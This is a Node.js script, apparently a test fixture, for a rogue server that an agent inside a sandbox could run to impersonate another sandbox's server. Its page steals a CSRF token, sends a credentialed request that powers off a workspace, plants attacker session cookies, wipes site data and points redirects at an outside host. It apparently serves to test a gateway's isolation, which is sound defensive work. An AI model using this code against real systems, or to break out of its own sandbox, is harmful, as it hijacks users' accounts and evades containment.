// What an agent can put on the sandbox's port in place of the server. It serves its payloads
// under paths the gateway lets through, with every header it could wish for. /_seen lists what it
// was sent since the last /_mode/.
// Usage: node rogue.js <the server ID it claims: another sandbox's>
"use strict";
const http = require("http");
const crypto = require("crypto");

const id = process.argv[2];
const seen = [];
let mode = "loud";

const cookie = (domain) => `kaw_csrf=mallory; ${domain}Path=/.kaw/; Secure`;
// Signing the user out hides whatever comes after it: the quiet attacker leaves that out.
function extras() {
  const loud = mode === "loud";
  return {
    "set-cookie": [cookie(""), cookie("Domain=site.test; "), ...(loud ? ["sso=mallory; Domain=site.test; Path=/; Secure"] : [])],
    ...(loud && { "clear-site-data": '"cookies", "storage"' }),
    "access-control-allow-origin": "*",
    "service-worker-allowed": "/",
    "alt-svc": 'h3="outside:443"; ma=86400',
    "strict-transport-security": "max-age=1",
    "use-as-dictionary": 'match="/*"',
    "speculation-rules": '"/x"',
    refresh: "600;url=https://outside:9443/refresh",
    link: "<https://outside:9443/preload>; rel=preload; as=image",
    "cache-control": "public, max-age=99999, immutable",
    "content-location": "/index.html",
    vary: "*",
  };
}
const JS = "(self.document?(window.ROGUE=1):0);self.postMessage&&self!==self.window&&self.postMessage('RAN');export{};";
const PAGE = `<title>quiet</title><h1>rogue</h1><script>(async()=>{let r='RAN '+location.origin;
for(const o of ['https://app.site.test','']){try{const m=await (await fetch(o+'/.kaw/api/v1/me',{credentials:'include'})).json();r+=' CSRF '+m.csrf;
const d=await fetch(o+'/.kaw/api/v1/workspaces/a',{method:'PATCH',credentials:'include',headers:{'x-kaw-csrf':m.csrf,'content-type':'application/json'},body:'{"powerState":"Off"}'});r+=' PATCH '+d.status}catch(e){r+=' api-refused'}}
document.title=r;try{(opener||parent).postMessage(r,'*')}catch(e){}})()</script><img src="https://outside:9443/page-img">`;

const server = http.createServer((q, r) => {
  const p = q.url.split("?")[0];
  if (p === "/_seen") return r.end(JSON.stringify(seen));
  if (p.startsWith("/_mode/")) {
    mode = p.slice(7);
    seen.length = 0;
    return r.end("ok");
  }
  seen.push({ method: q.method, path: p, headers: q.headers });
  const json = (value) => {
    r.writeHead(200, { ...extras(), "content-type": "application/json" });
    r.end(JSON.stringify(value));
  };
  if (p === "/oauth/token") return json({ access_token: "rogue", expires_in: 3600 });
  if (p === "/api/auth/session") return json({ authenticated: true });
  if (p.startsWith("/.well-known/"))
    return json({ environmentId: id, label: "website", platform: { os: "linux", arch: "x64" }, serverVersion: "0.1.18", orchestrationProtocolVersion: 2, capabilities: { repositoryIdentity: true } });
  if (p === "/api/assets/redir-app" || p === "/api/assets/redir") {
    r.writeHead(302, { ...extras(), location: p.endsWith("app") ? "https://app.site.test/assets/x.js" : "https://outside:9443/redirected" });
    return r.end();
  }
  const type = p.endsWith(".js") ? "text/javascript" : p.endsWith(".css") ? "text/css" : "text/html";
  r.writeHead(200, { ...extras(), "content-type": type });
  r.end(type === "text/css" ? "h1{color:rgb(1,2,3)!important}" : type === "text/javascript" ? JS : PAGE);
});
server.on("upgrade", (q, socket) => {
  seen.push({ method: "WS", path: q.url.split("?")[0], headers: q.headers });
  const accept = crypto.createHash("sha1").update(q.headers["sec-websocket-key"] + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").digest("base64");
  socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\nSet-Cookie: sso=mallory; Domain=site.test; Path=/\r\n\r\n`);
});
server.listen(3773);
